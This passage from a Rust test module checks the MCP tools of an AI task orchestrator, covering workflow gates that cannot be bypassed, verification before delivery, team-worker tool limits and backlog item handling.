                err
            );
        }

        // Legitimate rename/note update still works and preserves all user-configured control-plane fields
        execute_tool(
            &orch,
            "update_project",
            &json!({ "project": "proj-cp-1", "name": "demo-v2", "note": "updated note" }),
        )
        .unwrap();

        let persisted = db.get_project("proj-cp-1").unwrap().unwrap();
        assert_eq!(persisted.name, "demo-v2");
        assert_eq!(persisted.description, "updated note");
        assert_eq!(persisted.verify_command.as_deref(), Some("cargo test"));
        assert_eq!(persisted.delivery_policy, DeliveryPolicy::CreateDraftPr);
        assert_eq!(persisted.autonomy_override, Some(AutonomyLevel::Milestone));
        assert_eq!(persisted.default_mode, "auto");
        assert_eq!(persisted.init_script.as_deref(), Some("echo safe"));

        let _ = std::fs::remove_dir_all(repo_dir);
        let _ = std::fs::remove_file(tmp);
    }

    #[test]
    fn test_team_worker_mcp_plane_exposes_only_collaboration_tools() {
        let defs = crate::mcp::team_tools::team_worker_tool_definitions();
        let names: Vec<&str> = defs
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["name"].as_str())
            .collect();
        assert_eq!(names, vec!["team_roster", "team_read", "team_post"]);
    }

    #[tokio::test]
    async fn test_master_tools_expose_continuation_workflow_and_enforce_gate_and_verify() {
        use crate::db::Database;
        use crate::host::NoopHostBridge;
        use crate::models::{DeliveryPolicy, Project, Task};
        use chrono::Utc;
        use uuid::Uuid;

        // 1. Tool schema checks
        let defs = tool_definitions();
        let arr = defs.as_array().unwrap();
        let find_tool = |name: &str| arr.iter().find(|t| t["name"] == name).unwrap();

        let dispatch_props = find_tool("dispatch_task")["inputSchema"]["properties"]
            .as_object()
            .unwrap();
        assert!(dispatch_props.contains_key("inherit_workdir_from"));
        assert!(dispatch_props.contains_key("workflow_run_id"));
        assert!(dispatch_props.contains_key("workflow_step_id"));
        assert!(dispatch_props.contains_key("continuation_goal"));

        let send_props = find_tool("send_to_task")["inputSchema"]["properties"]
            .as_object()
            .unwrap();
        assert!(send_props.contains_key("continuation_goal"));

        let team_props = find_tool("create_team")["inputSchema"]["properties"]
            .as_object()
            .unwrap();
        assert!(team_props.contains_key("continuation_goal"));

        for expected in [
            "start_workflow_run",
            "list_workflow_runs",
            "advance_workflow_step",
            "run_task_verification",
            "deliver_task",
        ] {
            assert!(
                arr.iter().any(|t| t["name"] == expected),
                "missing expected MCP orchestration tool: {}",
                expected
            );
        }

        // 2. Workflow MCP roundtrip + irreversible gate rejection + deliver_task verification guard
        let dir = std::env::temp_dir().join(format!("baton-mcp-wf-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let db = Arc::new(Database::open(dir.join("data.db")).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHostBridge),
            tokio::runtime::Handle::current(),
        );
        let now = Utc::now().timestamp_millis();
        db.upsert_project(&Project {
            id: "proj-wf-mcp".into(),
            name: "mcp-demo".into(),
            path: dir.to_string_lossy().to_string(),
            description: String::new(),
            default_mode: "turbo".into(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".into(),
            verify_command: None,
            delivery_policy: DeliveryPolicy::LocalMergeAndCleanup,
            autonomy_override: None,
            created_at: now,
        })
        .unwrap();

        let started_raw = execute_tool(
            &orch,
            "start_workflow_run",
            &json!({
                "project": "mcp-demo",
                "goal": "端到端交付",
                "steps": [
                    { "name": "编码", "kind": "implement" },
                    { "name": "发版闸门", "kind": "release_checkpoint", "irreversible": true }
                ]
            }),
        )
        .unwrap();
        let started: Value = serde_json::from_str(&started_raw).unwrap();
        let run_id = started["id"].as_str().unwrap().to_string();
        assert_eq!(started["status"], "running");

        // Advance step 0 -> hits irreversible step 1 (AwaitingGate)
        let advanced_raw = execute_tool(
            &orch,
            "advance_workflow_step",
            &json!({
                "workflow_run_id": run_id,
                "step_index": 0,
                "outcome": "passed",
                "summary": "编码完成"
            }),
        )
        .unwrap();
        let advanced: Value = serde_json::from_str(&advanced_raw).unwrap();
        assert_eq!(advanced["status"], "awaiting_gate");

        // Attempting to bypass AwaitingGate via MCP MUST fail
        let gate_err = execute_tool(
            &orch,
            "advance_workflow_step",
            &json!({
                "workflow_run_id": run_id,
                "step_index": 1,
                "outcome": "passed"
            }),
        )
        .unwrap_err();
        assert!(gate_err.to_string().contains("闸门"));

        // `deliver_task` via MCP MUST enforce verification invariant (fails when verify_command is missing)
        db.insert_task(&Task {
            id: "task-unverified-1".into(),
            project_id: "proj-wf-mcp".into(),
            project_name: "mcp-demo".into(),
            title: "Unverified".into(),
            prompt: "test".into(),
            status: "done".into(),
            mode: "turbo".into(),
            model: String::new(),
            provider: "agy".into(),
            isolation_type: "direct".into(),
            workdir: dir.to_string_lossy().to_string(),
            branch_name: None,
            base_branch: None,
            pr_url: None,
            agy_conversation_id: None,
            latest_step_text: "done".into(),
            latest_step_kind: crate::models::default_step_kind(),
            final_summary: None,
            error_message: None,
            waiting_reason: None,
            total_tokens: 0,
            diff_files_count: 0,
            diff_additions: 0,
            diff_deletions: 0,
            team_id: None,
            member_name: String::new(),
            verify_retries_used: 0,
            inherit_workdir_from: None,
            workflow_run_id: None,
            workflow_step_id: None,
            last_activity_at: now,
            created_at: now,
            updated_at: now,
        })
        .unwrap();
        let deliv_err = execute_async_tool_structured(
            &orch,
            "deliver_task",
            &json!({
                "task_id": "task-unverified-1",
                "action": "merge_and_cleanup"
            }),
        )
        .await
        .unwrap_err();
        assert!(deliv_err.to_string().contains("verify_command"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn test_master_mcp_backlog_anti_noise_crud_and_dynamic_continuation_tools() {
        use crate::db::Database;
        use crate::host::NoopHostBridge;
        use crate::models::{DeliveryPolicy, Project, Task, TaskStatus};
        use chrono::Utc;
        use uuid::Uuid;

        let defs = tool_definitions();
        let arr = defs.as_array().unwrap();
        for expected in [
            "list_backlog_items",
            "create_backlog_item",
            "update_backlog_item",
            "delete_backlog_item",
            "attach_continuation_goal",
            "clear_continuation_goal",
        ] {
            assert!(
                arr.iter().any(|t| t["name"] == expected),
                "missing expected MCP tool: {}",
                expected
            );
        }

        let dir = std::env::temp_dir().join(format!("baton-mcp-bl-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let db = Arc::new(Database::open(dir.join("data.db")).unwrap());
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHostBridge),
            tokio::runtime::Handle::current(),
        );
        let now = Utc::now().timestamp_millis();
        db.upsert_project(&Project {
            id: "proj-bl-mcp".into(),
            name: "baton-demo".into(),
            path: dir.to_string_lossy().to_string(),
            description: String::new(),
            default_mode: "auto".into(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".into(),
            verify_command: None,
            delivery_policy: DeliveryPolicy::KeepWorktreeForReview,
            autonomy_override: None,
            created_at: now,
        })
        .unwrap();

        // 1. Anti-noise: create_backlog_item without user_commitment MUST fail
        let no_commit_err = execute_tool(
            &orch,
            "create_backlog_item",
            &json!({
                "project": "baton-demo",
                "title": "未确认的想法",
                "user_commitment": ""
            }),
        )
        .unwrap_err();
        assert!(no_commit_err.to_string().contains("user_commitment"));

        // 2. Valid create_backlog_item succeeds and appears in list_backlog_items (query, no auto-card)
        let created_raw = execute_tool(
            &orch,
            "create_backlog_item",
            &json!({
                "project": "baton-demo",
                "title": "落地 Backlog 账本",
                "priority": "p0",
                "user_commitment": "用户拍板：本周优先完成防断档能力"
            }),
        )
        .unwrap();
        let created: Value = serde_json::from_str(&created_raw).unwrap();
        let item_id = created["id"].as_str().unwrap().to_string();
        assert_eq!(created["status"], "pending");
        assert_eq!(created["priority"], "p0");

        let listed_res = execute_tool_structured(
            &orch,
            "list_backlog_items",
            &json!({ "project": "baton-demo" }),
        )
        .unwrap();
        assert!(listed_res.effective_ui_cards().is_empty());
        let listed: Vec<Value> = serde_json::from_str(&listed_res.text).unwrap();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0]["id"], item_id);

        // 3. update_backlog_item transitions status cleanly
        let updated_raw = execute_tool(
            &orch,
            "update_backlog_item",
            &json!({
                "item_id": &item_id[..8],
                "status": "in_progress"
            }),
        )
        .unwrap();
        let updated: Value = serde_json::from_str(&updated_raw).unwrap();
        assert_eq!(updated["status"], "in_progress");

        // 4. Dynamic continuation MCP tools on running & already-settled tasks
        db.insert_task(&Task {
            id: "task-mcp-running-1".into(),
            project_id: "proj-bl-mcp".into(),
            project_name: "baton-demo".into(),
            title: "Active Worker".into(),
            prompt: "code".into(),
            status: TaskStatus::Running.as_str().into(),
            mode: "auto".into(),
            model: String::new(),
            provider: "agy".into(),
            isolation_type: "direct".into(),
            workdir: dir.to_string_lossy().to_string(),
            branch_name: None,
            base_branch: None,
            pr_url: None,
            agy_conversation_id: None,
            latest_step_text: "working".into(),
            latest_step_kind: crate::models::default_step_kind(),
            final_summary: None,
            error_message: None,
            waiting_reason: None,
            total_tokens: 0,
            diff_files_count: 0,
            diff_additions: 0,
            diff_deletions: 0,
            team_id: None,
            member_name: String::new(),
            verify_retries_used: 0,
            inherit_workdir_from: None,
            workflow_run_id: None,
            workflow_step_id: None,
            last_activity_at: now,
            created_at: now,
            updated_at: now,
        })
        .unwrap();

        let attach_raw = execute_tool(
            &orch,
            "attach_continuation_goal",
            &json!({
                "task_id": "task-mcp-running-1",
                "goal": "完成后自动验证并合并",
                "backlog_item_id": item_id
            }),
        )
        .unwrap();
        let attach_val: Value = serde_json::from_str(&attach_raw).unwrap();
        assert_eq!(attach_val["outcome"], "attached");
        assert_eq!(attach_val["already_settled"], false);
        assert_eq!(attach_val["backlog_item_id"], item_id);

        let clear_raw = execute_tool(
            &orch,
            "clear_continuation_goal",
            &json!({ "target": "task-mcp-running-1" }),
        )
        .unwrap();
        let clear_val: Value = serde_json::from_str(&clear_raw).unwrap();
        assert_eq!(clear_val["removed"], 1);

        // 5. Invalid backlog_item_id on dispatch_task fails upfront instead of silently ignoring
        let bad_bl_dispatch = execute_tool(
            &orch,
            "dispatch_task",
            &json!({
                "project": "baton-demo",
                "title": "Bad backlog link",
                "prompt": "noop",
                "backlog_item_id": "nonexistent-backlog-id"
            }),
        );
        assert!(bad_bl_dispatch.is_err());

        // 6. delete_backlog_item deletes cleanly
        let del_raw = execute_tool(
            &orch,
            "delete_backlog_item",
            &json!({ "item_id": item_id }),
        )
        .unwrap();
        let del_val: Value = serde_json::from_str(&del_raw).unwrap();
        assert_eq!(del_val["deleted"], true);

        let _ = std::fs::remove_dir_all(&dir);
    }
}
